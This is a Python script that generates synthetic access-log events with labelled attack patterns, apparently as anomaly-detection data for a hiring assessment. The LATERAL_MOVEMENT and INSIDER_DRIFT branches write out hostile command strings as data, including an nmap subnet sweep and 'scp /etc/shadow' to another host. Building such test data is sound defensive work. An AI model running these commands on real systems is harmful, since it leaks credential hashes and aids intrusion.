import json
import random
from datetime import datetime, timedelta

# Synthetic Telemetry Data Generator for HirePro Assessment
# Generates realistic access-log dataset with injected attack taxonomy

ENTITIES = [
    {"entity_id": "usr-8001", "entity_type": "user", "normal_geo": "US-East", "normal_hours": (9, 18)},
    {"entity_id": "usr-8002", "entity_type": "user", "normal_geo": "US-West", "normal_hours": (8, 17)},
    {"entity_id": "svc-order-proc", "entity_type": "service_account", "normal_geo": "US-Central", "normal_hours": (0, 24)},
    {"entity_id": "edge-iot-factory-01", "entity_type": "edge_device", "normal_geo": "EU-West", "normal_hours": (0, 24)},
]

ATTACK_PATTERNS = [
    "NORMAL",
    "BRUTE_FORCE",
    "IMPOSSIBLE_TRAVEL",
    "CREDENTIAL_STUFFING",
    "LATERAL_MOVEMENT",
    "DEVICE_SPOOFING",
    "LOW_AND_SLOW_EXFILTRATION",
    "INSIDER_DRIFT"
]

def generate_telemetry_event(entity, pattern="NORMAL", base_time=None):
    if base_time is None:
        base_time = datetime.utcnow()

    event = {
        "entity_id": entity["entity_id"],
        "entity_type": entity["entity_type"],
        "timestamp": base_time.isoformat() + "Z",
        "source_ip": f"192.168.{random.randint(1, 255)}.{random.randint(1, 255)}",
        "geo_location": entity["normal_geo"],
        "resource_accessed": "/api/v1/data/read",
        "auth_method": "OAuth2_JWT",
        "session_duration": random.randint(30, 1800),
        "command_sequence": ["ls", "cd /app", "cat config.json"],
        "device_fingerprint": f"Linux-x86_64-MAC-{random.randint(10,99)}:AA:BB:CC",
        "label": pattern
    }

    if pattern == "BRUTE_FORCE":
        event["auth_method"] = "Password"
        event["command_sequence"] = []
        event["session_duration"] = 2
        event["label"] = "BRUTE_FORCE"

    elif pattern == "IMPOSSIBLE_TRAVEL":
        event["geo_location"] = "AP-South-1"
        event["label"] = "IMPOSSIBLE_TRAVEL"

    elif pattern == "CREDENTIAL_STUFFING":
        event["source_ip"] = "45.33.32.156"
        event["auth_method"] = "Password"
        event["label"] = "CREDENTIAL_STUFFING"

    elif pattern == "LATERAL_MOVEMENT":
        event["resource_accessed"] = "/admin/internal/database/dump"
        event["command_sequence"] = ["sudo su -", "nmap 10.0.0.0/24", "scp /etc/shadow admin@10.0.0.5:/tmp"]
        event["label"] = "LATERAL_MOVEMENT"

    elif pattern == "DEVICE_SPOOFING":
        event["device_fingerprint"] = "Windows-NT-10.0-MAC-FF:EE:DD"
        event["label"] = "DEVICE_SPOOFING"

    elif pattern == "LOW_AND_SLOW_EXFILTRATION":
        event["timestamp"] = (base_time.replace(hour=3, minute=15)).isoformat() + "Z"
        event["resource_accessed"] = "/export/customer_records_chunk"
        event["label"] = "LOW_AND_SLOW_EXFILTRATION"

    elif pattern == "INSIDER_DRIFT":
        event["command_sequence"] = ["chmod 777 /var/data", "chown root:root /app"]
        event["label"] = "INSIDER_DRIFT"

    return event

def generate_synthetic_dataset(num_samples=100, anomaly_ratio=0.10, output_path="synthetic_telemetry.json"):
    events = []
    start_time = datetime.utcnow() - timedelta(days=7)

    for i in range(num_samples):
        entity = random.choice(ENTITIES)
        is_anomaly = random.random() < anomaly_ratio
        pattern = random.choice(ATTACK_PATTERNS[1:]) if is_anomaly else "NORMAL"
        
        event_time = start_time + timedelta(minutes=i * 15)
        event = generate_telemetry_event(entity, pattern=pattern, base_time=event_time)
        events.append(event)

    with open(output_path, "w") as f:
        json.dump(events, f, indent=2)

    print(f"✔ Generated {num_samples} synthetic access-log events (Anomaly Ratio: {int(anomaly_ratio*100)}%) -> {output_path}")

if __name__ == "__main__":
    generate_synthetic_dataset(num_samples=200, anomaly_ratio=0.15)
